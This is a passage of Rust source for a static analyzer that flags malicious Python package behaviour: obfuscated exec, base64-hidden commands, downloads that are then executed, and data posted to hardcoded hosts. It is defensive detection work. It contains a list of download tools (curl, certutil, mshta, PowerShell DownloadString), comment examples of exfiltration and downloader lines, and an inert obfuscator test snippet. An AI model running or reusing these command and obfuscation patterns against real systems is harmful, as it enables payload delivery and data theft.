    f.visit_expr(expr);
    f.out
}

impl<'a> Visitor<'a> for ScopeWalk<'_, '_> {
    fn visit_stmt(&mut self, stmt: &'a Stmt) {
        match stmt {
            Stmt::FunctionDef(f) => {
                // A function whose text never mentions `chmod` can't make a file executable,
                // and neither can one inside it: nothing to walk.
                let (start, end) = (f.range.start().to_u32(), f.range.end().to_u32());
                let first = self.chmods.partition_point(|&at| at < start);
                if !self.chmods.get(first).is_some_and(|&at| at < end) {
                    return;
                }
                self.scopes.push(Scope::default());
                self.visit_body(&f.body);
                let scope = self.scopes.pop().unwrap_or_default();
                self.close(scope);
                return;
            }
            Stmt::Assign(it) => {
                let value = mentions(&it.value, self.names);
                let targets = it
                    .targets
                    .iter()
                    .flat_map(|t| mentions(t, self.names))
                    .collect();
                self.scope().assigns.push((targets, value));
            }
            Stmt::AnnAssign(it) => {
                if let Some(v) = &it.value {
                    let value = mentions(v, self.names);
                    let targets = mentions(&it.target, self.names).into_iter().collect();
                    self.scope().assigns.push((targets, value));
                }
            }
            _ => {}
        }
        visitor::walk_stmt(self, stmt);
    }

    fn visit_expr(&mut self, expr: &'a Expr) {
        if let Expr::Call(call) = expr {
            self.call(call);
        }
        visitor::walk_expr(self, expr);
    }
}

// ---------------------------------------------------------------------------------------------
// Values: what a plain name was assigned
// ---------------------------------------------------------------------------------------------

/// Every `name = value` (and `with value as name`) in the file, by name. File-wide like the
/// bindings: it lets a URL or a command be followed through the variable that holds it
/// (`url = 'https://h/x'`, then `requests.post(url, json=data)`).
#[derive(Default)]
struct Values<'a> {
    by_name: HashMap<&'a str, Vec<&'a Expr>>,
}

impl<'a> Visitor<'a> for Values<'a> {
    fn visit_stmt(&mut self, stmt: &'a Stmt) {
        match stmt {
            Stmt::Assign(it) => {
                if let [Expr::Name(target)] = it.targets.as_slice() {
                    self.by_name
                        .entry(target.id.as_str())
                        .or_default()
                        .push(&it.value);
                }
            }
            Stmt::AnnAssign(it) => {
                if let (Expr::Name(target), Some(value)) = (it.target.as_ref(), it.value.as_deref())
                {
                    self.by_name
                        .entry(target.id.as_str())
                        .or_default()
                        .push(value);
                }
            }
            Stmt::With(it) => {
                for item in &it.items {
                    if let Some(Expr::Name(target)) = item.optional_vars.as_deref() {
                        self.by_name
                            .entry(target.id.as_str())
                            .or_default()
                            .push(&item.context_expr);
                    }
                }
            }
            // `for chunk in r.iter_content()`: the loop variable holds pieces of the value.
            Stmt::For(it) => {
                if let Expr::Name(target) = it.target.as_ref() {
                    self.by_name
                        .entry(target.id.as_str())
                        .or_default()
                        .push(&it.iter);
                }
            }
            _ => {}
        }
        visitor::walk_stmt(self, stmt);
    }
}

/// A string the code builds, as far as it can be read without running it: the text known
/// statically (unknown parts left out), and whether program data went into it.
struct Built {
    text: String,
    data: bool,
}

/// How deep `built` follows names and calls (`a = b`, `b = c + d`, ...).
const BUILT_DEPTH: u8 = 6;

/// Calls that decode base64: a host or command kept as base64 in the code is read through them.
const BASE64_FNS: &[&str] = &[
    "base64.b64decode",
    "base64.urlsafe_b64decode",
    "base64.standard_b64decode",
    "base64.decodebytes",
    "base64.decodestring",
];

/// Request objects: built with the URL and the payload, sent later (`urlopen(req)`).
const REQUEST_TYPES: &[&str] = &[
    "urllib.request.Request",
    "urllib2.Request",
    "requests.Request",
    "httpx.Request",
];

/// Programs and PowerShell commands that download what a URL points to.
const DOWNLOADERS: &[&str] = &[
    "curl",
    "wget",
    "iwr",
    "irm",
    "invoke-webrequest",
    "invoke-restmethod",
    "downloadstring",
    "downloadfile",
    "downloaddata",
    "start-bitstransfer",
    "certutil",
    "bitsadmin",
    "mshta",
];

/// The host a command downloads from: it runs a download program and names a URL whose host
/// is written into the code (not this machine).
fn downloaded_from(command: &str) -> Option<String> {
    let lower = command.to_ascii_lowercase();
    let downloads = lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-'))
        .any(|word| DOWNLOADERS.contains(&word));
    if !downloads {
        return None;
    }
    extract_hosts(&lower)
        .into_iter()
        .find(|h| !(matches!(h.as_str(), "localhost" | "0.0.0.0") || h.starts_with("127.")))
}

fn decode_base64(text: &str) -> Option<String> {
    use base64::Engine;
    use base64::engine::general_purpose::{STANDARD, URL_SAFE};
    let clean: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    let bytes = STANDARD
        .decode(&clean)
        .or_else(|_| URL_SAFE.decode(&clean))
        .ok()?;
    String::from_utf8(bytes).ok()
}

// ---------------------------------------------------------------------------------------------
// Pass 2: facts
// ---------------------------------------------------------------------------------------------

struct Detector<'s> {
    source: &'s str,
    lines: &'s LineIndex,
    ctx: Ctx,
    loadtime: &'s HashSet<String>,
    names: HashMap<String, BTreeSet<String>>,
    facts: Vec<Fact>,
    imports: BTreeSet<String>,
    deferred_imports: BTreeSet<String>,
    loop_literals: HashMap<String, Vec<String>>,
    /// Inside a message (`raise`, `warnings.warn`, logging, `print`): URLs there are for
    /// people to read, not hosts the code contacts.
    quiet: u32,
    statement_starts: HashSet<u32>,
    /// Start offsets of docstrings, whose URLs are documentation, not hosts the code uses.
    docstrings: HashSet<u32>,
    pyarmor: Option<Fact>,
    /// Process calls that start a file made executable just before (`dropper_calls`).
    droppers: HashSet<u32>,
    /// What each plain name was assigned (`Values`).
    values: HashMap<&'s str, Vec<&'s Expr>>,
    /// Where downloaded files are saved: the path's name and its text, as far as known.
    downloads: Vec<(Option<String>, Option<String>)>,
    /// Process calls, to match against `downloads` once the file is read: start offset, whether
    /// it runs deferred, the names in the command and its text.
    started: Vec<(u32, bool, BTreeSet<String>, Option<String>)>,
    /// Ranges of the expressions called (`os.system` in `os.system(c)`): a reference anywhere
    /// else (`class S(socket.socket)`, an annotation, `run = subprocess.run`) only names the
    /// function.
    callees: HashSet<(u32, u32)>,
}

impl Detector<'_> {
    /// A behavior at `offset`. Importing a function runs nothing, so a binding site counts as
    /// deferred; its uses say when it runs.
    fn push(&mut self, capability: Capability, api: String, offset: u32, binding_site: bool) {
        let (line, column) = self.lines.position(offset);
        let snippet = self.lines.line_text(self.source, line);
        self.facts.push(Fact {
            capability,
            api,
            line,
            column,
            snippet,
            binding_site,
            deferred: binding_site || !self.ctx.executing,
        });
    }

    fn note_docstring(&mut self, body: &[Stmt]) {
        if let Some(Stmt::Expr(e)) = body.first()
            && matches!(e.value.as_ref(), Expr::StringLiteral(_))
        {
            self.docstrings.insert(e.value.range().start().to_u32());
        }
    }

    /// A name or attribute chain that resolves to a risky function: `subprocess.Popen`,
    /// `os.system`, or a local alias of one.
    fn reference(&mut self, expr: &Expr) {
        let mut seen = BTreeSet::new();
        for path in static_path(expr, &self.names) {
            let path = canonical(&path);
            // A bare builtin name counts only when called (see `visit_call`).
            if EXEC_BUILTINS.contains(&path.as_str()) && matches!(expr, Expr::Name(_)) {
                continue;
            }
            if let Some(cap) = classify(&path)
                && seen.insert(path.clone())
            {
                let range = expr.range();
                let start = range.start().to_u32();
                if self.callees.contains(&(start, range.end().to_u32())) {
                    self.push(cap, path, start, false);
                } else {
                    // Kept (the name may be called later) but marked as naming the function,
                    // not using it; it runs when the code around it does.
                    let (line, column) = self.lines.position(start);
                    let snippet = self.lines.line_text(self.source, line);
                    self.facts.push(Fact {
                        capability: cap,
                        api: path,
                        line,
                        column,
                        snippet,
                        binding_site: true,
                        deferred: !self.ctx.executing,
                    });
                }
            }
        }
    }

    fn call(&mut self, call: &ExprCall) {
        let start = call.range().start().to_u32();
        let funcs: Vec<String> = static_path(&call.func, &self.names)
            .iter()
            .map(|p| canonical(p))
            .collect();
        let first = call.arguments.args.first();
        // `self.distribution.fetch_build_eggs([...])`: setuptools installs those requirements
        // right then. The object is rarely a name we can follow, so the method name is enough.
        if let Expr::Attribute(a) = call.func.as_ref()
            && a.attr.as_str() == "fetch_build_eggs"
        {
            self.push(
                Capability::PkgInstall,
                "setuptools.Distribution.fetch_build_eggs".into(),
                start,
                false,
            );
        }
        // `getattr(os, 'system')(...)`, `importlib.import_module('os').system` are not plain
        // names or attribute chains, so `reference` never sees them.
        if !matches!(call.func.as_ref(), Expr::Name(_) | Expr::Attribute(_)) {
            for func in &funcs {
                if let Some(cap) = classify(func) {
                    self.push(cap, func.clone(), start, false);
                }
            }
        }
        for func in &funcs {
            match func.as_str() {
                "eval"
                    if first
                        .and_then(evaluated_name)
                        .is_some_and(|n| HIDDEN_BUILTINS.contains(&n.as_str())) =>
                {
                    self.push(
                        Capability::CodeObfuscated,
                        API_EVALUATED_NAME.into(),
                        start,
                        false,
                    );
                }
                // Running a fixed string (`eval('__IPYTHON__')`) runs code that is right there.
                "exec" | "eval" | "compile" | "execfile"
                    if first.is_some_and(|a| string_value(a).is_some()) => {}
                "exec" | "eval" | "compile" | "execfile" => {
                    self.push(Capability::CodeDynamic, func.clone(), start, false);
                    if first.is_some_and(|a| self.decodes(a)) {
                        self.push(
                            Capability::CodeObfuscated,
                            API_DECODED_EXEC.into(),
                            start,
                            false,
                        );
                    } else if first.is_some_and(|a| self.fetched(a, 0)) {
                        self.push(
                            Capability::CodeObfuscated,
                            API_DOWNLOADED_EXEC.into(),
                            start,
                            false,
                        );
                    }
                }
                "__import__" | "importlib.import_module"
                    if first.is_some_and(|a| string_value(a).is_none()) =>
                {
                    if let Some(Expr::Name(n)) = first
                        && let Some(values) = self.loop_literals.get(n.id.as_str()).cloned()
                    {
                        if self.ctx.executing {
                            self.imports.extend(values);
                        } else {
                            self.deferred_imports.extend(values);
                        }
                        continue;
                    }
                    if anchored_import(call, self.source) {
                        continue;
                    }
                    self.push(
                        Capability::CodeDynamic,
                        format!("{func}(<non-literal>)"),
                        start,
                        false,
                    );
                }
                f if f.contains("pyarmor") => self.armored(start),
                _ => {}
            }
        }
        if let Some(host) = self.data_sent_to_literal_host(call, &funcs) {
            self.push(Capability::NetSend, host, start, false);
        }
        if let Some(func) = funcs
            .iter()
            .find(|f| classify(f) == Some(Capability::ExecProcess))
        {
            if self.droppers.contains(&start) {
                self.push(Capability::ExecDropped, func.clone(), start, false);
            }
            self.process_command(call, start);
        }
        self.note_download(call, &funcs);
    }

    /// `urlretrieve(url, path)`, `open(path, 'wb').write(resp.content)`,
    /// `Path(path).write_bytes(resp.content)`: a file saved from the network.
    fn note_download(&mut self, call: &ExprCall, funcs: &[String]) {
        let target = if funcs.iter().any(|f| f.ends_with("urlretrieve")) {
            call.arguments.args.get(1).or_else(|| {
                call.arguments
                    .keywords
                    .iter()
                    .find(|k| k.arg.as_ref().is_some_and(|a| a.as_str() == "filename"))
                    .map(|k| &k.value)
            })
        } else if let Expr::Attribute(a) = call.func.as_ref()
            && matches!(a.attr.as_str(), "write" | "write_bytes")
            && call
                .arguments
                .args
                .first()
                .is_some_and(|d| self.fetched(d, 0))
        {
            self.file_of(&a.value, 0)
        } else {
            None
        };
        if let Some(target) = target {
            let name = match target {
                Expr::Name(n) => Some(n.id.to_string()),
                _ => None,
            };
            let text = self.built(target, 0).map(|b| b.text);
            self.downloads.push((name, text));
        }
    }

    /// The path a file object or `Path` was opened on: `open(p, 'wb')`, `Path(p)`, following
    /// names (`with open(p, 'wb') as f`).
    fn file_of<'e>(&'e self, expr: &'e Expr, depth: u8) -> Option<&'e Expr> {
        if depth > BUILT_DEPTH {
            return None;
        }
        match expr {
            Expr::Call(c)
                if static_path(&c.func, &self.names).iter().any(|p| {
                    matches!(
                        canonical(p).as_str(),
                        "open" | "io.open" | "pathlib.Path" | "Path"
                    )
                }) =>
            {
                c.arguments.args.first()
            }
            Expr::Name(n) => self
                .values
                .get(n.id.as_str())?
                .iter()
                .find_map(|v| self.file_of(v, depth + 1)),
            _ => None,
        }
    }

    /// Process calls that start a file saved from the network (`note_download`): the command
    /// names the same variable or contains the same path. Checked once the whole file is read,
    /// since the download may sit in another function.
    fn downloaded_then_started(&mut self) {
        let started = std::mem::take(&mut self.started);
        for (start, deferred, names, text) in started {
            let hit = self.downloads.iter().any(|(name, path)| {
                name.as_ref().is_some_and(|n| names.contains(n))
                    || path.as_ref().is_some_and(|p| {
                        p.trim().len() >= 4 && text.as_ref().is_some_and(|t| t.contains(p.trim()))
                    })
            });
            if hit {
                let (line, column) = self.lines.position(start);
                self.facts.push(Fact {
                    capability: Capability::ExecDropped,
                    api: API_DOWNLOADED_FILE.into(),
                    line,
                    column,
                    snippet: self.lines.line_text(self.source, line),
                    binding_site: false,
                    deferred,
                });
            }
        }
    }

    /// What a process call's command says: a download program run on a hardcoded URL
    /// (`curl https://h/x.exe -o ...`, PowerShell `iwr`), or a command decoded from base64 or a
    /// compressed blob (`[python, '-c', b64decode(blob)]`).
    fn process_command(&mut self, call: &ExprCall, start: u32) {
        let args_kw = call.arguments.keywords.iter().find(|k| {
            k.arg
                .as_ref()
                .is_some_and(|a| matches!(a.as_str(), "args" | "command" | "cmd"))
        });
        let Some(command) = call.arguments.args.first().or(args_kw.map(|k| &k.value)) else {
            return;
        };
        // Every name in the command, inside lists and f-strings too.
        struct Names(BTreeSet<String>);
        impl<'a> Visitor<'a> for Names {
            fn visit_expr(&mut self, expr: &'a Expr) {
                if let Expr::Name(n) = expr {
                    self.0.insert(n.id.to_string());
                }
                visitor::walk_expr(self, expr);
            }
        }
        let mut found = Names(BTreeSet::new());
        found.visit_expr(command);
        let names = found.0;
        self.started.push((
            start,
            !self.ctx.executing,
            names,
            self.built(command, 0).map(|b| b.text),
        ));
        if let Some(host) = self
            .built(command, 0)
            .and_then(|b| downloaded_from(&b.text))
        {
            self.push(Capability::ExecDownload, host, start, false);
        }
        if call.arguments.args.iter().any(|a| self.base64_or_packed(a)) {
            self.push(
                Capability::CodeObfuscated,
                API_DECODED_COMMAND.into(),
                start,
                false,
            );
        }
    }

    /// The string `expr` builds, read statically: literals, f-strings, `+`, `%` and `.format`,
    /// lists (a command's arguments, joined with spaces), base64 of a literal, and names
    /// followed to what they were assigned. A name assigned more than once counts only when
    /// its values agree on the host.
    fn built(&self, expr: &Expr, depth: u8) -> Option<Built> {
        if depth > BUILT_DEPTH {
            return None;
        }
        let next = depth + 1;
        match expr {
            Expr::StringLiteral(s) => Some(Built {
                text: s.value.to_str().to_string(),
                data: false,
            }),
            Expr::BytesLiteral(b) => Some(Built {
                text: String::from_utf8_lossy(&b.value.bytes().collect::<Vec<u8>>()).into_owned(),
                data: false,
            }),
            Expr::FString(f) => {
                let text = &self.source[f.range().start().to_usize()..f.range().end().to_usize()];
                let start = text.find(['"', '\'']).map_or(0, |i| i + 1);
                Some(Built {
                    text: text[start..].to_string(),
                    data: text.contains('{') && !text.contains("{{"),
                })
            }
            Expr::BinOp(b) if b.op == Operator::Add => {
                let left = self.built(&b.left, next)?;
                let right = self.built(&b.right, next);
                Some(Built {
                    data: left.data || right.as_ref().is_none_or(|r| r.data),
                    // An unknown part is marked like an f-string's, `{}`.
                    text: left.text + &right.map(|r| r.text).unwrap_or_else(|| "{}".into()),
                })
            }
            Expr::BinOp(b) if b.op == Operator::Mod => {
                let left = self.built(&b.left, next)?;
                Some(Built {
                    text: left.text,
                    data: left.data || carries_data(&b.right),
                })
            }
            Expr::List(l) => self.joined(&l.elts, next),
            Expr::Tuple(t) => self.joined(&t.elts, next),
            Expr::Call(c) => {
                if let Expr::Attribute(a) = c.func.as_ref() {
                    match a.attr.as_str() {
                        "format" => {
                            let base = self.built(&a.value, next)?;
                            return Some(Built {
                                text: base.text,
                                data: base.data
                                    || c.arguments.args.iter().any(carries_data)
                                    || c.arguments.keywords.iter().any(|k| carries_data(&k.value)),
                            });
                        }
                        "decode" | "encode" | "strip" | "rstrip" | "lstrip" => {
                            return self.built(&a.value, next);
                        }
                        _ => {}
                    }
                }
                let decodes_base64 = static_path(&c.func, &self.names)
                    .iter()
                    .any(|p| BASE64_FNS.contains(&canonical(p).as_str()));
                if decodes_base64 {
                    let encoded = self.built(c.arguments.args.first()?, next)?;
                    if encoded.data {
                        return None;
                    }
                    return Some(Built {
                        text: decode_base64(&encoded.text)?,
                        data: false,
                    });
                }
                None
            }
            Expr::Name(n) => {
                let mut found: Option<Built> = None;
                for value in self.values.get(n.id.as_str())? {
                    let Some(b) = self.built(value, next) else {
                        continue;
                    };
                    match &mut found {
                        None => found = Some(b),
                        Some(f) => {
                            let host = |t: &str| extract_hosts(t).into_iter().next();
                            if host(&f.text) != host(&b.text) {
                                return None;
                            }
                            f.data |= b.data;
                        }
                    }
                }
                found
            }
            _ => None,
        }
    }

    fn joined(&self, items: &[Expr], depth: u8) -> Option<Built> {
        let mut text = String::new();
        let mut data = false;
        for item in items {
            match self.built(item, depth) {
                Some(b) => {
                    text.push_str(&b.text);
                    data |= b.data;
                }
                None => data = true,
            }
            text.push(' ');
        }
        Some(Built { text, data })
    }

    /// Does `expr` hold what a network call returned (`requests.get(u).text`, `resp.read()`
    /// after `resp = urlopen(u)`), following names to what they were assigned?
    fn fetched(&self, expr: &Expr, depth: u8) -> bool {
        if depth > BUILT_DEPTH {
            return false;
        }
        match expr {
            Expr::Call(c) => {
                static_path(&c.func, &self.names)
                    .iter()
                    .any(|p| classify(p) == Some(Capability::NetOutbound))
                    || self.fetched(&c.func, depth + 1)
                    || c.arguments.args.iter().any(|a| self.fetched(a, depth + 1))
            }
            Expr::Attribute(a) => self.fetched(&a.value, depth + 1),
            Expr::Subscript(s) => self.fetched(&s.value, depth + 1),
            Expr::Name(n) => self
                .values
                .get(n.id.as_str())
                .is_some_and(|vs| vs.iter().any(|v| self.fetched(v, depth + 1))),
            _ => false,
        }
    }

    /// Does this expression decode data with a decoder proper (`base64.b64decode`,
    /// `zlib.decompress`), not just bytes to text? A process started with such an argument runs
    /// a command kept hidden in the code.
    fn base64_or_packed(&self, expr: &Expr) -> bool {
        struct Find<'n> {
            names: &'n HashMap<String, BTreeSet<String>>,
            found: bool,
        }
        impl<'a> Visitor<'a> for Find<'_> {
            fn visit_expr(&mut self, expr: &'a Expr) {
                if let Expr::Call(c) = expr
                    && static_path(&c.func, self.names)
                        .iter()
                        .any(|p| DECODERS.contains(&canonical(p).as_str()))
                {
                    self.found = true;
                }
                visitor::walk_expr(self, expr);
            }
        }
        let mut f = Find {
            names: &self.names,
            found: false,
        };
        f.visit_expr(expr);
        f.found
    }

    fn armored(&mut self, offset: u32) {
        if self.pyarmor.is_none() {
            let (line, column) = self.lines.position(offset);
            self.pyarmor = Some(Fact {
                capability: Capability::CodeObfuscated,
                api: API_PYARMOR.into(),
                line,
                column,
                snippet: self.lines.line_text(self.source, line),
                binding_site: false,
                deferred: false,
            });
        }
    }

    /// Does this expression decode data on the way (`base64.b64decode(...)`, `zlib.decompress`,
    /// `''.join(chr(c) for c in ...)`, `Fernet(key).decrypt(...)`)? A decoding method may be
    /// bound to a name first (`d = f.decrypt`, then `d(blob)`).
    fn decodes(&self, expr: &Expr) -> bool {
        struct Find<'n> {
            names: &'n HashMap<String, BTreeSet<String>>,
            values: &'n HashMap<&'n str, Vec<&'n Expr>>,
            found: bool,
        }
        impl<'a> Visitor<'a> for Find<'_> {
            fn visit_expr(&mut self, expr: &'a Expr) {
                if let Expr::Call(c) = expr
                    && let Expr::Name(n) = c.func.as_ref()
                    && let Some(values) = self.values.get(n.id.as_str())
                {
                    for value in values {
                        match value {
                            Expr::Attribute(a)
                                if matches!(
                                    a.attr.as_str(),
                                    "decode" | "decompress" | "fromhex" | "decrypt"
                                ) =>
                            {
                                self.found = true;
                            }
                            // `d = lambda x: marshal.loads(zlib.decompress(x))`, then `d(blob)`.
                            Expr::Lambda(l) => self.visit_expr(&l.body),
                            _ => {}
                        }
                    }
                }
                if let Expr::Call(c) = expr {
                    let paths = static_path(&c.func, self.names);
                    if paths.iter().any(|p| {
                        let p = canonical(p);
                        DECODERS.contains(&p.as_str()) || p == "chr" || p.ends_with(".decode")
                    }) {
                        self.found = true;
                    }
                    if let Expr::Attribute(a) = c.func.as_ref()
                        && matches!(
                            a.attr.as_str(),
                            "decode" | "decompress" | "fromhex" | "decrypt"
                        )
                    {
                        self.found = true;
                    }
                }
                visitor::walk_expr(self, expr);
            }
        }
        let mut f = Find {
            names: &self.names,
            values: &self.values,
            found: false,
        };
        f.visit_expr(expr);
        f.found
    }

    /// `requests.post('https://host/x', data=secrets)`: a request to a host written into the
    /// code that carries program data, as an argument or inside the URL. In code that runs at
    /// install or import, the URL may also be held in a variable, built with `+` or `.format`,
    /// or kept as base64 (`built`). A request object (`urllib.request.Request(url, data=...)`)
    /// counts where it is built.
    fn data_sent_to_literal_host(&self, call: &ExprCall, funcs: &[String]) -> Option<String> {
        if !funcs.iter().any(|f| {
            classify(f) == Some(Capability::NetOutbound) || REQUEST_TYPES.contains(&f.as_str())
        }) {
            return None;
        }
        let url_kw = call
            .arguments
            .keywords
            .iter()
            .find(|k| k.arg.as_ref().is_some_and(|a| a.as_str() == "url"));
        let url_expr = call.arguments.args.first().or(url_kw.map(|k| &k.value))?;
        // Call-time code counts only a URL written in the call: SDKs keep their service's URL
        // in a variable and send to it from methods (pytest's pastebin, scikit-learn's OpenML).
        if !self.ctx.executing && !matches!(url_expr, Expr::StringLiteral(_) | Expr::FString(_)) {
            return None;
        }
        let url = self.built(url_expr, 0)?;
        let lower = url.text.trim_start().to_ascii_lowercase();
        if !SCHEMES.iter().any(|s| lower.starts_with(s)) {
            return None;
        }
        let host = extract_hosts(&lower).into_iter().next()?;
        // `urlretrieve(url, filename, reporthook, data)`: only the fourth carries a payload.
        let payload_from = if funcs.iter().any(|f| f.ends_with("urlretrieve")) {
            3
        } else {
            1
        };
        let sends = (url.data && data_in_query_or_host(&lower))
            || call
                .arguments
                .args
                .iter()
                .skip(payload_from)
                .any(carries_data)
            || call.arguments.keywords.iter().any(data_keyword);
        sends.then_some(host)
    }

    fn hosts(&mut self, text: &str, offset: u32) {
        if self.quiet > 0 {
            return;
        }
        for host in extract_hosts(text) {
            self.push(Capability::NetHost, host, offset, false);
        }
        if let Some(flag) = crate::model::agent_unchecked_flag(text) {
            self.push(Capability::ExecAgent, flag.into(), offset, false);
        }
    }
}

/// Does program data go into a URL's query string or host name (`?h={host}`,
/// `{data}.probe.example`), as opposed to its path (`/repos/{name}`, `/vi/{id}/x.jpg`)?
/// A lookup names what it fetches in the path; a probe carries what it collected in the query
/// or the host it resolves. `text` marks an unknown part `{...}` (f-string, `+`, `.format`) or
/// `%s` (`%` formatting).
fn data_in_query_or_host(text: &str) -> bool {
    let marked = |part: &str| part.contains('{') || part.contains('%');
    let rest = SCHEMES
        .iter()
        .find_map(|s| {
            text.get(..s.len())
                .filter(|p| p.eq_ignore_ascii_case(s))
                .map(|_| &text[s.len()..])
        })
        .unwrap_or(text);
    let host_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    marked(&rest[..host_end]) || rest.find('?').is_some_and(|q| marked(&rest[q..]))
}

/// Keyword arguments that carry a request's payload, when not a literal.
/// An opaque `**kw` doesn't count: clients pass their settings that way (fsspec's GitHub
/// filesystem, `**self.kw` holding the user's own auth for the API it wraps); a literal
/// `**{'data': x}` is read like the keywords it spells.
fn data_keyword(k: &Keyword) -> bool {
    match k.arg.as_ref() {
        Some(a) => payload_keyword(a.as_str()) && carries_data(&k.value),
        None => match &k.value {
            Expr::Dict(d) => d.iter().any(|item| {
                item.key
                    .as_ref()
                    .and_then(string_value)
                    .is_some_and(|key| payload_keyword(&key))
                    && carries_data(&item.value)
            }),
            _ => false,
        },
    }
}

fn payload_keyword(name: &str) -> bool {
    matches!(
        name,
        "data" | "json" | "files" | "params" | "headers" | "body" | "content" | "cookies"
    )
}

/// Does this argument carry values from the program? Literals and lambdas don't; containers do
/// if anything inside does.
fn carries_data(expr: &Expr) -> bool {
    match expr {
        Expr::StringLiteral(_)
        | Expr::BytesLiteral(_)
        | Expr::NumberLiteral(_)
        | Expr::BooleanLiteral(_)
        | Expr::NoneLiteral(_)
        | Expr::EllipsisLiteral(_)
        | Expr::Lambda(_) => false,
        Expr::Dict(d) => d.iter().any(|item| {
            item.key.is_none()
                || item.key.as_ref().is_some_and(carries_data)
                || carries_data(&item.value)
        }),
        Expr::List(l) => l.elts.iter().any(carries_data),
        Expr::Tuple(t) => t.elts.iter().any(carries_data),
        Expr::Set(s) => s.elts.iter().any(carries_data),
        _ => true,
    }
}

impl<'a> Visitor<'a> for Detector<'_> {
    fn visit_stmt(&mut self, stmt: &'a Stmt) {
        self.statement_starts.insert(stmt.range().start().to_u32());
        match stmt {
            Stmt::FunctionDef(f) => self.note_docstring(&f.body),
            Stmt::ClassDef(c) => self.note_docstring(&c.body),
            // `from os import system`: record where the risky function is imported, so a
            // renamed or indirect use still counts.
            Stmt::ImportFrom(it) if it.level == 0 => {
                let module = it.module.as_ref().map(|m| m.as_str()).unwrap_or("");
                for alias in &it.names {
                    let path = canonical(&format!("{module}.{}", alias.name.as_str()));
                    if let Some(cap) = classify(&path) {
                        self.push(cap, path, alias.range().start().to_u32(), true);
                    }
                    if module.contains("pyarmor") || alias.name.as_str().contains("pyarmor") {
                        self.armored(alias.range().start().to_u32());
                    }
                }
            }
            Stmt::Import(it) => {
                for alias in &it.names {
                    if alias.name.as_str().contains("pyarmor_runtime") {
                        self.armored(alias.range().start().to_u32());
                    }
                }
            }
            Stmt::Raise(_) | Stmt::Assert(_) => {
                self.quiet += 1;
                visitor::walk_stmt(self, stmt);
                self.quiet -= 1;
                return;
            }
            // `__copyright__ = '... (https://example.org)'`: package metadata, not a host the
            // code talks to.
            Stmt::Assign(it)
                if it.targets.iter().all(|t| {
                    matches!(t, Expr::Name(n) if n.id.starts_with("__") && n.id.ends_with("__"))
                }) =>
            {
                self.quiet += 1;
                visitor::walk_stmt(self, stmt);
                self.quiet -= 1;
                return;
            }
            _ => {}
        }
        if !self.visit_load_aware(stmt) {
            visitor::walk_stmt(self, stmt);
        }
    }

    fn visit_expr(&mut self, expr: &'a Expr) {
        if self.visit_lambda_deferred(expr) {
            return;
        }
        match expr {
            Expr::Name(n) if n.ctx.is_load() => self.reference(expr),
            Expr::Attribute(a) if a.ctx.is_load() => {
                self.reference(expr);
                // Only the outermost chain counts: `urllib.request.urlopen` is one reference.
                if let Expr::Attribute(_) | Expr::Name(_) = a.value.as_ref() {
                    self.visit_inner_of_chain(&a.value);
                    return;
                }
            }
            Expr::Call(call) => {
                let func = call.func.range();
                self.callees
                    .insert((func.start().to_u32(), func.end().to_u32()));
                self.call(call);
                if is_message_call(call) {
                    self.quiet += 1;
                    visitor::walk_expr(self, expr);
                    self.quiet -= 1;
                    return;
                }
                // `setup(url=..., project_urls={...})`: where the project lives, as metadata.
                if is_setup_call(call) && call.arguments.keywords.iter().any(is_metadata_keyword) {
                    self.visit_expr(&call.func);
                    for arg in &call.arguments.args {
                        self.visit_expr(arg);
                    }
                    for kw in &call.arguments.keywords {
                        let quiet = u32::from(is_metadata_keyword(kw));
                        self.quiet += quiet;
                        self.visit_expr(&kw.value);
                        self.quiet -= quiet;
                    }
                    return;
                }
            }
            Expr::StringLiteral(s) => {
                let start = s.range().start().to_u32();
                if !self.docstrings.contains(&start) {
                    self.hosts(s.value.to_str(), start);
                }
            }
            Expr::FString(f) => {
                let range = f.range();
                let text =
                    self.source[range.start().to_usize()..range.end().to_usize()].to_string();
                self.hosts(&text, range.start().to_u32());
            }
            _ => {}
        }
        visitor::walk_expr(self, expr);
    }
}

/// `setup(...)`, `setuptools.setup(...)`: the packaging metadata call of a `setup.py`.
fn is_setup_call(call: &ExprCall) -> bool {
    match call.func.as_ref() {
        Expr::Name(n) => n.id.as_str() == "setup",
        Expr::Attribute(a) => a.attr.as_str() == "setup",
        _ => false,
    }
}

/// Keywords of `setup()` that say where a project lives.
fn is_metadata_keyword(kw: &ruff_python_ast::Keyword) -> bool {
    kw.arg.as_ref().is_some_and(|a| {
        matches!(
            a.as_str(),
            "url" | "download_url" | "project_urls" | "home_page" | "homepage"
        )
    }) && !kw.value.is_call_expr()
}

/// `print(...)`, `warnings.warn(...)`, `logger.warning(...)` and the like.
fn is_message_call(call: &ExprCall) -> bool {
    match call.func.as_ref() {
        Expr::Name(n) => matches!(n.id.as_str(), "print" | "warn"),
        Expr::Attribute(a) => matches!(
            a.attr.as_str(),
            "warn" | "debug" | "info" | "warning" | "error" | "exception" | "critical" | "log"
        ),
        _ => false,
    }
}

impl<'a> LoadAware<'a> for Detector<'_> {
    fn ctx(&mut self) -> &mut Ctx {
        &mut self.ctx
    }
    fn runs_at_load(&self, function: &str) -> bool {
        self.loadtime.contains(function)
    }
}

impl Detector<'_> {
    /// Walk below an attribute chain without classifying its prefixes (`urllib.request` inside
    /// `urllib.request.urlopen`), but still visiting anything else inside (`f(x).y`).
    fn visit_inner_of_chain(&mut self, expr: &Expr) {
        match expr {
            Expr::Attribute(a) => self.visit_inner_of_chain(&a.value),
            Expr::Name(_) => {}
            other => self.visit_expr(other),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn apis(src: &str) -> Vec<String> {
        let mut v: Vec<String> = analyze(src)
            .facts
            .iter()
            .map(|f| format!("{} {}", f.capability, f.api))
            .collect();
        v.sort();
        v.dedup();
        v
    }

    #[test]
    fn builtins_fetched_by_evaluating_their_names() {
        // The shape of one obfuscator template (inert): an alias of eval made by evaluating
        // "eval", builtins rebuilt through it, then a decoded string run.
        let src = "import base64\n_____ = eval('eval')\n__ = _____('exec')\n\
                   __(base64.b64decode(b'cGFzcw==').decode())\n";
        assert_eq!(
            apis(src),
            vec![
                "code.dynamic exec",
                "code.obfuscated builtin fetched by evaluating its name",
                "code.obfuscated runs code decoded at runtime",
            ]
        );
        // Through the alias, a name resolves like the name itself.
        assert_eq!(
            apis("e = eval('eval')\nrun = e('os.system')\nimport os\nrun('id')\n"),
            vec![
                "code.obfuscated builtin fetched by evaluating its name",
                "exec.process os.system",
            ]
        );
